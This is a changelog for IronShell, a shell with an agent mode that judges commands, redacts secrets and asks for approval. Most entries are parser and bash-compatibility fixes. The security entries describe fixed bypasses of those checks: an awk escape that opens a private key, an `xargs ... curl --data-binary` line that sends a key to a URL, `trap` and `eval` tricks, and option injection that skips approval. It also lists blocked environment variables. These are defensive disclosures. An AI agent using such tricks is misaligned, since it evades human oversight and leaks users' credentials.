# Changelog

All notable changes to IronShell will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.0.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

### Data and parsers (round 115)

- **Fixed (`date_parse` `%Z`):** `%Z` now resolves standard named timezone abbreviations (`UTC`, `GMT`, `PST`/`PDT`, `EST`/`EDT`, `CST`/`CDT`, `MST`/`MDT`, `CET`/`CEST`, `BST`, `EET`/`EEST`, `IST`, `JST`, `KST`, `SGT`, `AEST`/`AEDT`, `NZST`/`NZDT`, `UTC±HH[:MM]`, `GMT±HH[:MM]`, and more) and DST-aware IANA timezone names (`America/New_York`, `Asia/Tokyo`, etc.) to UTC instead of silently ignoring them. When both `%z` and `%Z` are present, the explicit numeric `%z` offset wins; an unrecognized `%Z` without `%z` now fails loudly with `E_BAD_VALUE` rather than silently assuming UTC.
- **Fixed (archive `{exclude: [...]}` on direct key paths):** in agent mode, `tar_create`, `zip_create`, and `zip_add` now drop private-key files passed directly as a single `String` path (or inside an `Array`) when matched by `{exclude: [...]}` (matching against both the caller-supplied path and the stored entry name/leaf), while still refusing unexcluded key members and destination archive paths (`args[0]`) at runtime and in `--explain`.
- **Fixed (`project_version` `Chart.yaml`):** `Chart.yaml` is now parsed through the YAML parser with numeric-text preservation (`yaml::parse_preserving_numeric_text`), preserving unquoted numeric version spellings (`1.10`, `1.0`, `007`) through YAML anchors/aliases, next-line values, merge keys (`<<: *defaults`), and flow-style mappings (`{version: 1.10, appVersion: 2.0}`).
- **Fixed (`from_yaml` flow-sequence mappings):** YAML 1.2 single-pair mappings inside flow sequences (`[a, b: c]`, `[a, "k": 1, b:]`) now parse as single-entry Records (`["a", {"b": "c"}]`), while plain scalars containing unspaced colons (`http://example.com`, `nginx:latest`, `12:30`) remain Strings and nested unbraced mappings (`[a: b: c]`) remain refused.

### Shell language (round 115)

- **Fixed (`ish -b`, `< /dev/zero` / `/dev/urandom` / `/dev/random`):** `<` redirections from endless devices are now materialized lazily on first actual read, so non-reading commands such as `[ -p /dev/stdin ] < /dev/zero`, `[ -c /dev/stdin ] < /dev/urandom`, and `echo ok < /dev/zero` succeed without triggering the endless-input refusal, while unbounded readers (`cat < /dev/zero`) are still refused and bounded readers (`head -c 8 < /dev/zero`) still work.
- **Fixed (`ish -b`, `test` on `/dev/stdout` and `/dev/stderr`):** `test` and `[` now track the actual destination of descriptors 1 and 2 across redirections (`> f`, `2> err`, `> /dev/null`, `2>&1`), pipelines (`| cat`), command substitutions (`$(...)`), and the process's own handles, so `-f`, `-p`, `-c`, and `-s` on `/dev/stdout`, `/dev/stderr`, `/dev/fd/1`, `/dev/fd/2`, `/proc/self/fd/1`, and `/proc/self/fd/2` match bash on Windows and Unix alike.
- **Fixed (`ish -b`, `/dev/stdin` after replacing an open `< file`):** `< file` now captures the opened file's identity (volume serial + NTFS file index on Windows; dev + inode on Unix) and a per-path replacement generation bumped by in-process `rm` and `sed -i`. When a script removes and recreates, moves over, or `sed -i`-rewrites a file already open on `< file`, `/dev/stdin` reads the original captured bytes from offset 0 (without disturbing the enclosing command's offset) and `test -f`/`-s` reports the original open file, while in-place `>>` continues to see the modified inode.

### Shell language (round 125)

- **Fixed (`ish -b`, `cat` of standard input among files):** in a pipeline whose stages run at the same time (one of them a program, or an endless source), `cat - f`, `cat f -` and `cat /dev/zero f` (whose device is given on the pipe) were run as a filter that passes on complete lines, so an input with no line break (`/dev/zero`) or an endless one (`yes | cat - f | head -2 | env cat`) grew to a quarter of the memory budget and ended with E_BUDGET_EXCEEDED. Each operand now takes its turn as in GNU cat: a file is read whole, its error written between its neighbours' output, and standard input is passed on as it comes, so `cat /dev/zero f | head -c 3 | od` prints three NUL bytes and `cat f /dev/zero | head -c 3` gives `x`, a newline and a NUL, with status 141 under `pipefail` as in bash (36 of 37 cases compared with bash 5.2 match; the other is the stream order below).
- **Fixed (`ish -b` on macOS, a pipeline that now and then ran to `--timeout`):** the stages of a streaming pipeline start their programs from threads of their own, and macOS has no call that makes a pipe close-on-exec at once (`pipe()`, then `FD_CLOEXEC` on each end), so a program started by one stage could inherit an end of a pipe another stage was making. A reader that ended then did not end its writer: `/bin/sh -c 'while :; do echo y; done' | awk '{print NR ":" $0}' | { head -1; }` ran to `--timeout` in some CI runs. Pipes are now made, and programs started, one at a time there; Linux, the BSDs and Windows make them close-on-exec in one step and are unchanged.
- **Known limit:** with only in-process stages, `yes | cat - f | head -2` is still refused as an endless input with no reader that stops it, where bash prints `y` twice; with a program in the pipeline (`... | head -2 | env cat`) it runs. A planner run there could take the text `cat` adds after its input for that input (`yes | cat - f | grep -m1 x`, which bash never finishes, would print `x`), so it is refused rather than run.
- **Not changed:** when the caller merges the shell's two streams outside the script (`ish -b -c 'cat f nosuch' 2>&1`), the error comes before the output, where bash writes them in the order `cat` reached them; with `2>&1` inside the script the order is bash's. This was so before round 125, also with no `-` among the operands.

### Shell language and YAML (round 124)

The last LOW notes of the round 119 and 120 reviews.

- **Fixed (`ish -b`, the name of `/dev/stdin` over a device):** with an endless device as a command's input (`< /dev/zero`, `< /dev/urandom`), an operand `/dev/stdin`, `/dev/fd/0` or `/proc/self/fd/0` was shown as the device's name, so `head -c 2 /dev/stdin /dev/stdin < /dev/zero` printed `==> /dev/zero <==` and `grep -c x /dev/stdin /dev/null < /dev/urandom` printed `/dev/zero:...`; they print the name as written, as bash does.
- **Fixed (YAML, `?` before a flow indicator):** a `?` before `,`, `]`, `}` or the end of a flow collection is the explicit-key indicator, as YAML 1.2 and PyYAML read it. `[?]` and `[?, a]`, an entry with an empty (null) key, which a Record cannot hold, are refused by name as the block form is (they were read as the text `?`); `{k: ?}`, which PyYAML refuses, is refused (it was the text `?`); `[? ]`, `{? }` and `{? : 1}` get the same refusal in place of a JSON parse error. `[-]` is still the text `-`, and `?a` and `a?` stay plain text, as YAML 1.2 reads them.
- **Fixed (`ish -b`, `head` of an endless device beside a file):** `head -c 1 /dev/zero /dev/null` was refused as an endless input with no reader that stops it, and with a program later in the pipeline `head -c 2 f /dev/zero | od` grew to the memory budget (E_BUDGET_EXCEEDED, 512 MB), as the device was given as an endless pipe that `head` read whole for each operand. `head` now takes exactly N bytes, or N lines of `/dev/urandom`, of a device it names, as bash does (`head -c 2000000 /dev/zero f | env wc -c` is 2000031). What it cannot take exactly (`head -n 1 /dev/zero f`: `/dev/zero` has no line break, so bash never finishes; more than 16 MiB) is refused, never printed short.
- **Fixed (CI):** clippy 1.101's `manual_range_patterns` (`'E' | 'F' | 'G'` in `grep`'s option parsing), which failed the Lint and feature jobs of `master` once CI took Rust 1.101.0.
- **Known limit (fixed in round 125):** `cat /dev/zero f | head -c 3 | od` (a device and a file given to `cat`, with a program later in the pipeline) stopped with E_BUDGET_EXCEEDED, where bash prints three NUL bytes.

### AI engines (round 123)

The two LOW notes of round 119's IronWorks review.

- **Fixed (IronWorks probe and the `IRONWORKS_KEY`):** the probe that decides whether IronWorks is running, and the AI server's backend detection, sent `IRONWORKS_KEY` with their first request to whatever listened at the IronWorks address, `127.0.0.1:8080` by default, which is also llama.cpp's server's default port. The first request now carries no key, and the key is sent only to a server that answers it with 401 or 403 (`ai::ironworks_probe_tests`, against a loopback server that records the header).
- **Fixed (AI server status of the `ironworks` provider):** it checked `127.0.0.1:8080` whatever `IRONWORKS_URL` or `IRONWORKS_HOST` named; it now connects to the address the engine uses, with an 800 ms limit.

### Shell language (round 121)

A test pass over the round 120 fixes. No security finding; `grep` of a device with `-o`, `-v`, `-A`, `-n -b`, several operands and a missing one, and 24 more YAML flow cases against PyYAML, behave as GNU grep and PyYAML do (or are refused where bash never ends).

- **Fixed (`ish -b`, `read -n` with `-d`):** the delimiter of `-d` ends a `read -n N`, as in bash: `read -r -d , -n 5 x` of `ab,cd` is `ab` and leaves `cd`, a newline is an ordinary character under `-d ,`, and `-d ''` stops at a NUL. A newline ended every `read -n` (`ab,cd`), and a read that came to the end of its input before its delimiter had status 0 when the input ended with a newline (bash: 1).
- **Known, not changed:** `{k: ?}` reads as the text `?`, which PyYAML refuses.

### Data, parsers and shell language (round 120)

A test pass over the round 119 fixes. No security finding. The 18 time zone cases checked against Python's `zoneinfo` (Sydney, Lord Howe's 30-minute change, Dublin's negative summer time, Apia's skipped day, Santiago, Gaza, New York in 1918 and Chicago's local mean time) all agree.

- **Fixed (`ish -b`, `grep` of an endless device):** `grep` takes `/dev/zero`, `/dev/urandom` and `/dev/random` as operands, as `cat` and `head` do: `grep -m1 -a x /dev/urandom` printed `grep: /dev/urandom: No such file or directory` (exit 2) on Windows, and so did `grep x /dev/stdin < /dev/urandom` since round 119. A `grep` that prints no lines but stops (`-m1 -c`, `-l`, `-L`) on a device runs (`grep -m1 -c x < /dev/urandom` was refused as an endless input while `cat /dev/urandom | grep -m1 -c x` ran); `-l` and `-L` stop at the first selected line, as GNU's do. `tr a b /dev/stdin < /dev/zero` names `/dev/stdin` in GNU's `extra operand` error again.
- **Fixed (`ish -b`, `read -n`):** `read -n N` reads exactly N characters and leaves a newline after them for the next read, as bash does: `printf 'ab\ncd\n' | while read -r -n1 c` gives six reads (`a b '' c d ''`), where it gave four and took each newline with the character before it. In a UTF-8 locale a byte that starts no character (`\x80`) is one character, and an incomplete sequence takes the byte that makes it invalid (`\xc3a` is one), as bash's `read` counts them over glibc, so `read -r -n 3 x < /dev/urandom` takes three (it took five or more); under the script's own C locale (`LC_ALL=C`) the count is in bytes.
- **Fixed (`from_yaml`, flow collections):** a flow item, key or value that starts with `- ` (`[- a]`, `{k: - b}`, `{- k: b}`) or a value that starts with `? ` (`{k: ? b}`) is E_BAD_VALUE, as PyYAML refuses it and as the block reader refuses `a: - b`; it was the text `- a`. A flow mapping key with no value (`{x}`, `{x, y: 1}`, `{"x"}`) is null, as PyYAML reads it; it was refused as "not valid JSON".
- **Known, not changed:** with `< /dev/zero` and the other devices, a `head` header and `grep -H` name the device, not `/dev/stdin` as bash does (`==> /dev/zero <==`). `[?]`, `[x, ?]` and `{? : 1}` hold a null key in PyYAML; IronShell reads `[a, ?]` as the text `?` and refuses the others.

### Data, parsers and shell language (round 119)

A test pass over the round 115 fixes. No security finding; the IronWorks default engine was reviewed too (its prompts are scrubbed of privately entered secrets as every provider's are, its variables are steering-blocked, and its probe is one loopback request with no redirects).

- **Fixed (`date_parse` with an IANA `%Z`):** a clock time in a spring-forward gap is read with the offset before the change, as Python's `zoneinfo` and Temporal's "compatible" read it: `2024-03-10 02:30 America/New_York` is `07:30Z` (03:30 EDT). It was `06:30Z`, which is 01:30 EST, an hour before the time written.
- **Fixed (`from_yaml`, flow collections):** a line that opens a flow collection but does not parse as one (`[: x]`, `[&a k: v, *a]`) was read as a block mapping whose key starts with `[`, giving `{"[": "x]"}`; it is E_BAD_VALUE now, and so is a flow collection used as a block key (`[a, b]: c`, which was the String key `"[a, b]"`). An anchor or alias on a key inside a flow collection (`{&a k: v}`, which kept `&a k` as the key) and an empty flow key (`{: x}`) are refused as the block reader refuses them. An explicit key inside a flow collection is read as YAML reads it: `[? k : v]` is `[{k: v}]`, `{? k}` is `{k: null}` (they were the keys `"? k"` and a syntax error).
- **Fixed (`ish -b`, `/dev/stdin` of an endless device):** an in-process tool given `/dev/stdin`, `/dev/fd/0` or `/proc/self/fd/0` as an operand with `< /dev/zero`, `/dev/urandom` or `/dev/random` reads the device, as Linux reopens the name: `head -c 2 /dev/stdin < /dev/zero` prints two bytes. It was refused as an endless input no reader stops, and before a program stage (`| od`) held 512 MB before it was refused.
- **Fixed (`ish -b`, `read -n`):** `read -r -n N` (and `read -r`) from an endless device stops it once it has what it wants (`read -r -n 3 x < /dev/urandom` was refused); a loop that reads on is still refused. `read -n N` drops NUL bytes and does not count them, as bash does: `printf 'a\0b\0cd' | read -r -n 2 x` is `ab` (it was `a`).

### IronManager (round 116)

- The 33 `im_*` builtins that act (`im_run`, `im_sweep`, `im_call`, `im_plan`, the
  four person-only decisions and the rest) are refused inside a filesystem
  transaction (`E_POLICY_DENY`, before anything runs), as other builtins a
  rollback cannot undo are: `tx_rollback` would have reported a clean undo over
  work IronManager had started. The read-only `im_*` builtins still run.
- Known limit: the `im_*` worked examples show only refusals, as a call that gets
  past its argument checks runs the `ironmanager` program; 20 optional
  parameters are listed in `tests/fixtures/optional-example-gaps.txt`.

### IronManager options (round 118)

- **Fixed:** 11 `im_*` builtins passed IronManager an option its command does
  not have, or left out one it requires, so clap refused every call, and 3 more
  (`im_launch`, `im_run`, `im_propose`) whenever a certain option was given.
  Each was run against the `ironmanager` program (commit `2982611`) and now
  reaches it:
  - `im_transcript` takes `session` (a transcript file or a Claude Code session
    id), not `worker`;
  - `im_settings` takes `worker`, and `im_review` no longer passes `--json`;
  - `im_export` takes `worker` and `format` (`"bridge"` or `"recording"`);
  - `im_calibrate` takes `model` (with `provider`, `cases`, `max_budget_usd`),
    and `im_irongate_charge` takes `audit` (with `principal`, `dry_run`);
  - `im_lease_block` takes `until` (RFC 3339 in UTC or milliseconds since the
    epoch) or `mins`, and `reason`;
  - `im_found` founds an IronDirector: `{director, budget_usd, parent?}`;
  - `im_reclaim` takes `amount_usd`; `im_delegate` takes `manager_state`,
    `director`, `director_state` and `top_up`, and `im_director_steer` passes
    its `message` as `--note` and takes `halt` and `resume`;
  - `im_memory_sync` takes `evidence`; `im_launch` and `im_run` take `dry_run`,
    and `im_launch` takes `max_turns`.
  An option a command lacks (`im_launch`'s `dir`, `im_run`'s `best_of` and
  `proactive`, `im_propose`'s `admit`, `im_export`'s `dir`, `im_found`'s
  `manager`, `goal`, `root` and `checks`) is `E_BAD_ARG` naming where it
  belongs. A unit test now records the words each builtin passes and checks
  them against the options `ironmanager <command> --help` lists.
- `im_transcript` runs with no approval, so its session is judged as `cat`
  judges a path: a file by the read jail and the private-key rule (and passed
  on as the absolute path judged), and an id by the read jail on the Claude
  Code projects folder IronManager searches (`CLAUDE_CONFIG_DIR/projects`, else
  `~/.claude/projects`), which is outside the workspace, so in agent mode an id
  is `E_OUTSIDE_WORKSPACE`; `im_call("transcript", ...)` asks for approval.
  `im_delegate`'s `manager_state` and `director_state` are judged as `state` is.
- **Fixed (LOW):** an acting `im_*` call with a state folder outside the
  workspace, and an `im_call` the generic surface refuses (a person-only
  command, `report --done`, a second `--state`), were given an approval token
  first and refused only after it was approved. They are now refused before
  the gate, and `--explain` says `deny` for them.

### IronManager arguments (round 117)

- **Fixed (security, MEDIUM):** IronManager's `--state` is a global option whose
  last value wins, so a `--state` among a caller's words (`im_call`'s args, or
  the `extra` list of `im_rank`, `im_compare`, `im_irongate_catalog` and the
  acting builtins) replaced the state directory the call had been checked for:
  `im_rank({extra: ["--state", "C:/elsewhere"]})` read another manager's journal
  with no approval in agent mode. Such a word is now `E_POLICY_DENY` in every
  mode; name the directory with the `state` option, which is jailed.
- **Fixed (security, MEDIUM):** the read-only builtins that take caller words
  (`im_rank`, `im_compare`, `im_irongate_catalog`, `im_memory_recall`) run with
  no approval, yet passed any option on, and the files IronManager reads for
  them (`--config`, `--evidence`, `--store`, the folder of a `--run`
  `label=dir`, the `states` of `im_compare`) were not judged. Each word is now
  checked against the options of its `ironmanager` command (another option is
  `E_POLICY_DENY`, naming them; `im_call` runs it with approval), and each file
  is judged by the read jail (`E_OUTSIDE_WORKSPACE`) and the private-key rule
  (`E_POLICY_DENY`) before IronManager runs.
- **Fixed:** every option value goes to IronManager as one word
  (`--note=-x`), so a value that starts with `-` reaches it as a value;
  clap read it as the next option and the call failed.
- **Fixed:** `im_rank` passed `objective` as `--objective`, which
  `ironmanager rank` does not take, so the call always failed inside
  IronManager; it is now `E_BAD_ARG` naming `im_init`, the builtin that takes an
  objective.

## [14.1.0] - 2026-12-17

### Security and data (round 113)

- **Fixed (S-H1 of round 112, a round 111 D-M2 regression):** a CSV/TSV JSON cell skipped strict JSON redaction whenever the text rule hid any value in that cell, leaking sibling array, short-string, numeric (`pin`/`otp`), escaped-string and nested-object secrets through `cat`, `file.read`, `to_csv`, `--deterministic` and MCP. JSON documents, JSONL lines and CSV JSON cells are now structurally span-redacted in place (`redact_json_text_spans`), hiding every secret member (`redact_json` and `name`/`value` pairs alike) while preserving original whitespace, numeric spellings (`1e5`, `NaN`), duplicate keys, array brackets and JSON Schema property descriptors, followed by the full text and escape passes.
- **Fixed (S-H2 of round 112, pre-existing):** JSON text redaction (`cat` of `.json`/`.jsonl` and `to_csv`) now hides non-adjacent `name`/`value` pairs (such as Azure CLI `slotSetting`, Kubernetes `valueFrom` and `to_csv`'s sorted `type`), one-line arrays under secret names (`{"password": ["hunter2"]}`), and backslash-escaped values without digits (`"pass\tword"`, `"abc\\def"`, `"a\"quoted\"b"`, `PASSWORD=hun\ter`, `password: "hun\\ter"`). Direct `redact_json` callers also recognize `name`/`value` pairs.
- **Fixed (S-M1 of round 112, pre-existing):** in agent mode `tar`, `xargs`, `rsync` and GNU `--files0-from` (`sort`, `wc`, `du`) file-list options now resolve GNU `getopt_long` unique long-option prefixes (`--files=`, `--files-f`, `--files0=`, `--files0-f=`, `--arg=`, `--arg-f=`), treat `tar`'s `--null`/`--no-null` positionally (judging both line and NUL splits when `--null` trails), and recursively expand nested `--files-from`/`-T`/`--add-file`/`-C`/`--directory`/`--null`/`--no-null` directives inside a tar list file; each key-naming list is refused with `E_POLICY_DENY` before approval and `--explain` reports `deny`.
- **Fixed (S-L3, S-L4, S-L6 of round 112):** `SYSTEMD_LESS` is refused as a steering variable; zip archives with unsupported compression methods (such as BZIP2 method 12 and LZMA method 14) no longer suggest `zip_extract` on refusal or call the archive damaged/truncated from `zip_extract`; `test -e /dev/stdout` (and `/dev/stderr`, `/dev/fd/1`, `/dev/fd/2`) works in `--agent` mode on Windows without `E_OUTSIDE_WORKSPACE`.

### Known limits

- **Data / parsers (non-security):** `date_parse` `%Z` ignores named timezone abbreviations (e.g. `PST`, `EST`, `CET`, `JST`) and treats them as UTC; archive `exclude` cannot drop a key file passed directly as a single `String` path (use directory exclusion); `project_version` does not read YAML aliases, next-line values or flow-style `Chart.yaml` mappings; YAML flow sequence `[a, b: c]` is not read as a single-pair mapping element.
- **POSIX subset (`ish -b` on Windows, non-security):** replacing, moving over, or `sed -i`-rewriting a file already open on `< file` causes `/dev/stdin` to reopen the replacement file at that path rather than the unlinked inode; `[ -p /dev/stdin ] < /dev/zero` (and `/dev/urandom`, `/dev/random`) triggers the endless-input check before `[` runs; `test -f` and `test -p` on `/dev/stdout`/`/dev/stderr`/`/dev/fd/1`/`/dev/fd/2` remain false (`-e`, `-a`, `-r`, `-w`, `-L`, `-h` are true).
- **Security (accepted LOWs):** base64 of a compressed private key is read under text rules rather than decompressed in-process (documented in `AGENTS.md`); scripts fed to an external interpreter on stdin (`env sh < s.sh`) or via `awk -f` go to the approval gate (which hashes stdin into the token) rather than pre-gate code scanning; `ish -b mv` and `ln` naming a private key are denied outright rather than asking for approval (unlike `file.move`).

### Security (round 111)

- **Fixed (S-M1 of round 111, pre-existing):** in agent mode a `tar` file list given by the combined option letters (`tar cfT - list`, `tar -cfT - list`, `tar -cTf list -`) was not read, so a list naming a private key reached the approval gate, and approving it archived the key; the separated forms (`-T list`, `--files-from=list`) were already refused. The first word without a dash and each dash cluster are now read as GNU tar and bsdtar read them, every letter that takes an argument taking the next word in order, and each word either reading takes as a list is judged; `--explain` says `deny` for them.

### Data (round 111)

- **Fixed (D-M2 of round 111, security, pre-existing):** in agent mode a name/value secret inside a JSON cell of a CSV (`{"name": "API_KEY", "value": ...}`, also `Name`/`Value` and `key`/`val`) printed under `cat` and in `to_csv` output, and a cell that strict JSON refuses (`NaN`, `Infinity`, a trailing comma) was not read at all. Such a cell is now redacted as the same JSON text in a `.json` file is, which also keeps the rest of the cell as written (D-L1: duplicate keys and number spellings were rewritten); a cell that rule hides nothing in is still read as JSON and redacted by its keys.
- **Fixed (D-M1 of round 111):** the refusals of the formats round 110a made opaque named routes that do not work: `tar_extract`/`zip_extract` for an `.msi` (an OLE2 file), and "the program for its format, as an approved command", which the same rule refuses before approval. They now say what does work (listing, hashing, moving, unpacking it outside agent mode, or the operator setting `IRONSHELL_SECRETS` to allow), and call a disk image, help file or installer what it is rather than "compressed data". The refusals themselves are unchanged.

### Shell language (round 111)

- **Fixed (B-H1 of round 111, a round 110c regression):** `/dev/stdin` and `/dev/fd/0` reopened a `<` file by the path as written, so after a `cd` they read another file of that name or failed (`{ cd d; cat < /dev/stdin; } < in.txt`); the file is now held by its absolute path, and one removed since (`{ rm f; cat < /dev/stdin; } < f`) is read from the bytes already held.
- **Fixed (B-H2 of round 111, a round 110c regression):** `[ -p /dev/stdin ] < /dev/null` was true; an input redirected from a device is a character device to `test` (`-c` true, `-p` false).
- **Fixed in part (B-M1 of round 111):** on Windows, `test -e`, `-a`, `-r`, `-w`, `-L` and `-h` of `/dev/stdout`, `/dev/stderr` and `/dev/fd/1`/`2` were false; they are true, as in bash. `-p` and `-c` of them, which depend on what the output is, stay false.

### Data (round 110)

- **Fixed (D-M1 of round 109: a size cap no setting raises):** the errors of a whole-file read past 100 MiB (`file.read`, `cat`, `gzip_read`, `open` and the other whole-file readers) said to "raise max_file_size_mb", which no flag, variable or file sets; they now name the limit and point to `head`, `tail`, `line_read` or `gzip_decompress`, and no longer repeat the builtin's name (`gzip_read: gzip_read:`).
- **Fixed (D-L4 of round 109):** `file://./x` and `file://../x` suggest the relative path, not the device path `//./x`.

### Security (round 110b)

- **Fixed (S-H5 of round 109: `budget` pages printed secrets):** a page of `budget(N, K)` (the next page `--budget`'s hint names, also under `--deterministic` and over MCP) was rendered as AECON from the unredacted rows, and the text redactor could not see a cell that `@nest` (`cfg.password` under `@nest cfg`), `@same` or `@const` wrote away from its name. In agent mode the rows of a page, and the value `aecon(...)` writes, are now redacted by each field's full path before they are rendered (the stderr note counts what the page shows), and AECON table text with column directives is read by output redaction with the shell's own AECON reader and redacted the same way, so `cat` of such a file and a `page` field are covered too. Tested for `@const`, `@same`, `@prefix`, `@suffix`, `@dict` and `@nest`, whole and partial pages, agent and `--deterministic` output and `mcp stdio`.
- **Fixed (S-H6 of round 109: `to_csv` of a nested record):** `to_csv` writes a nested record as JSON in a quoted cell with its quotes doubled, which neither the column name nor the JSON pair rule saw. Output redaction now reads such a cell as a CSV reader does, parses it as JSON and redacts it by its keys, whatever the column is called (also in a CSV file read with `cat`). The serialisers keep the real values, so a file written from `to_csv`, `to_json` and kin holds them; only what is printed is redacted. Every builtin that writes a structured value as text was checked with nested secrets (`to_csv`, `to_json`, `to_jsonl`, `to_yaml`, `to_toml`, `aecon`, `budget`, `str`, `to_string`, `json.stringify`, interpolation, `inspect`, `to_entries`, `join`).
- **Fixed (S-M2 of round 109, D-L2 of round 109: statement forms that printed):** C++ direct initialization (`std::string password("...")`, `QString password ( "..." )`), `const char password[] = {"..."}`, a comment before the brace, `{{"..."}}`, `{ std::string("...") }`, raw strings (`R"(...)"`), adjacent literals (judged joined), a map entry `{"password", "..."}`; SQL `REPLACE INTO`, `INSERT OR REPLACE`, `INSERT IGNORE`, `INSERT ... SELECT`, a literal named by its alias in a select list (`MERGE ... USING (SELECT '...' AS password)`), `$$...$$` and `$tag$...$tag$` literals, literals joined by `||` and the rows of `COPY ... FROM stdin`; hostapd's `wpa_psk=` and `psk = "..."` with white space. The 108a readers were extended by tokenising, with no new pattern per form. Still printed (no name marks them): an `INSERT` with no column list, a positional aggregate and an SQL hex literal.
- **Fixed (S-L1 of round 109, D-L1 of round 109: `#define` narrowed by 108a):** a `#define` whose name ends in a secret's word (`WIFI_PASSWORD`, `DB_PASSWORD`, `SECRET_KEY`, `AUTH_TOKEN`) hides its literal as `NAME = "..."` does, whatever it looks like; names that only hold a `KEY` (`FM_KEY_SBI`, `X_KEYGEN_ML_DSA`) or describe the secret (`TOKEN_KIND_IDENT`, `PASSWORD_PROMPT`, `TOKEN_PREFIX`) keep 108a's looks-like rule and print.
- **Fixed (S-L2 of round 109: steering names):** `CONFIG_SITE`, `CONFIG_SHELL`, `MAKEINFO`, `F77`, `F90`, `F95`, `GFORTRAN`, `WINDRES`, `DLLTOOL`, `LIPO`, `LZOP`, `CUDA_PATH`, `CUDA_HOME`, `CUDA_ROOT` and the families `GS_*`, `PERLIO*`, `PERL5*`, `EMACS*`, `PUB_*`, `FLUTTER_*`, `NDK_*` and `ANDROID_*` are refused (`CUDA_VISIBLE_DEVICES` is still set).
- **Fixed (S-L3 of round 109: approval asked for a call that could not run):** `npm.run` (and `pnpm`, `yarn`, `bun`) with a `cwd` outside the workspace or no directory, and `mcp_connect` to a link-local or metadata host, are refused before the gate, and `--explain` says `deny`.
- **Fixed (D-L3 of round 109: quadratic statement readers):** a `/*` never closed was searched for to the end of the text from each declaration and `INSERT`; the readers now look at most 4 KiB ahead for a comment's end and 64 KiB along a row (200,000 such lines: 24 s before, 1.1 s now).
- **Fixed (D-L5 of round 109):** a `grep -H` or `grep -r` line of a file named `passwd` (`etc/passwd:root:x:0:0:...`, and `passwd:root:x:0:0:...` or `passwd:1:root:x:...` for one in the current folder) prints as written: the last name of a path is a file name whatever its extension, and a bare `passwd:` before a line in passwd(5)'s form (seven fields, no password in the second, numeric ids) is that file's line.

### Shell language (round 110c)

- **Fixed (security, agent mode):**
  - S-M1 of round 109 (regression from 108c's B-L4): awk processes the escapes of a `-v` value, so `awk -v 'f=kk\056der' '{getline l < f}'` (also `\x2e`, `kk.de\162`, gawk's `kk\.der`) opened `kk.der` while the judge read the text as written: it asked for approval, and once approved printed the key. The value of `-v NAME=VALUE`, `-vNAME=VALUE`, `--assign` and of a `NAME=VALUE` operand among the files (which awk sets when it reaches it, so it may override a `-v`) is judged in every reading a known awk makes of it: as written, with gawk's escapes (`\ooo`, `\xHH` with two digits at most, `\c` read as `c`, a backslash before a line break dropped), with mawk's and BusyBox's (an unknown escape keeps its backslash), and cut at a NUL as the C library opens a name. `ENVIRON[...]` stays a name made at run time. Probed live against Git's gawk 5.4.
  - The command of `eval` and the action of `trap` in a `sh -c` string were not judged as commands: `sh -c 'f=k.der; trap '\''od $f'\'' EXIT'` asked for approval and would print the key (round 109's binary too). They are read as commands of the string, with its variables and directory, `eval`'s where it stands and a `trap`'s at the end of the string, when it runs; one whose words cannot be known is a command made at run time. An approval token of such a string now binds those commands, so a token of an earlier round does not approve it.
  - Lists of names read by a name of standard input: with the B-M5 fix, `printf 'kk.der\n' | xargs -a /dev/stdin -I{} curl --data-binary @{} URL` opened a list the judge did not read (`-a FILE` was read as a file of that name) and sent the key once approved; `tar -T /dev/stdin` (`--files-from=/dev/fd/0`) and GNU's `--files0-from=/dev/stdin` (`sort`, `wc`, `du`; `--files0-from` was not read at all, also with `-`) did so on round 109's binary too. Each is now the command line's standard input when it is known, as `-T -` was, and a key it names is refused. `curl -K /dev/stdin` is read as `-K -` is.
  - A command substitution in a `sh -c` string that reads standard input (`f=$(cat /dev/stdin)`) or a file not there yet (`echo kk.der > l; od $(cat l)`) was read as empty; it is now a word made at run time. `awk --assign VALUE` (two words) read VALUE as the program text.
- **Fixed (`ish -b`, the `/dev/stdin` family; B-M1 to B-M6 of round 109):**
  - B-M1 (residual of round 107's B-H1): a compound command in a `sh -c` or `bash -c` string redirected from a quoted `"/dev/stdin"` or `'/dev/fd/0'` (`while ...; done < "/dev/stdin"`, `{ read a; read b; } < "/dev/fd/0"`) failed on Windows with `No such file or directory`: the judge of round 108c read the redirection as text and the quote hid it, and a compound's redirection is no command's. The judge now takes the `<` targets of each command of the string as the string's own lexer reads them, the compound's included.
  - B-M5: `xargs -a /dev/stdin` (`--arg-file=/dev/fd/0`) and `trap "cat /dev/stdin" EXIT` were proven not to read the name and given a pipe the MSYS runtime cannot open. A wrapper's own options that name it read it, and `trap`'s action is a command.
  - B-M6: when the shell's own standard input is a pipe (`printf a | ish -b -c "sh -c 'cat /dev/stdin'"`, an agent framework's `subprocess.run(..., input=...)`, `printf a | sh helper.sh` inside a script), a program that names `/dev/stdin` inherited the pipe and failed. By the same rule as for any other pipe, it is given the rest of the shell's input as a file, read to its end first (until `--timeout`; an endless one ends with E_BUDGET_EXCEEDED past a quarter of the memory budget). A program proven not to read it (`[ -p /dev/stdin ]`) still inherits the pipe.
  - B-M2: the in-process `grep` and `sort` failed on a `/dev/stdin`, `/dev/fd/0` or `/proc/self/fd/0` operand (status 2); they read the command's standard input, a `<` file again from its start as Linux reopens it, and `grep -H` names it as written.
  - B-M3: `test` and `[` file operators on those names were always false on Windows (`if [ -p /dev/stdin ]` missed piped input) and asked of this process's own descriptor elsewhere. They judge the command's standard input: a pipe or a here-string exists, is readable and writable, is `-p` and has no size (`-s` false, as Linux's `stat` of a pipe); a `<` file is that file (`-f`, `-s`); a terminal or the null device is `-c`; each name is `-L`.
  - B-M4: `cmd < /dev/stdin` inside a loop or group fed by `< file` read from the offset its commands share; it opens the file again from its start, as Linux does, and the shared offset does not move (`while read l; do cat < /dev/stdin; done < f` prints all of `f` on each pass). An earlier `< f` of the same command is reopened the same way, and an earlier here-string stays the input (`cat <<< w < /dev/stdin`, which read the outer input).
  - 360 cases ({pipe, here-string, `<` file, a script whose own input is a pipe} x 30 readers, in-process tools, test operators and programs, x {alone, a group with a second reader, a `while read` loop}) were recorded from bash 5.2: 358 match (round 109's binary: 224); the other two are the documented B-L2 of round 108c (a program reading one line of a pipe by name takes all of it on Windows).
- **Fixed (LOW):** `wc` pads a `/dev/stdin` operand of a pipe to 7, as it pads `-` (`printf b | wc -l /dev/stdin f`), and counts a `<` file's size for it; `${u:?$v}` with `$v` empty and `${u:?""}` say `u: ` as bash 5.2 does, and only `${u:?}` with no word says `parameter null or not set`.
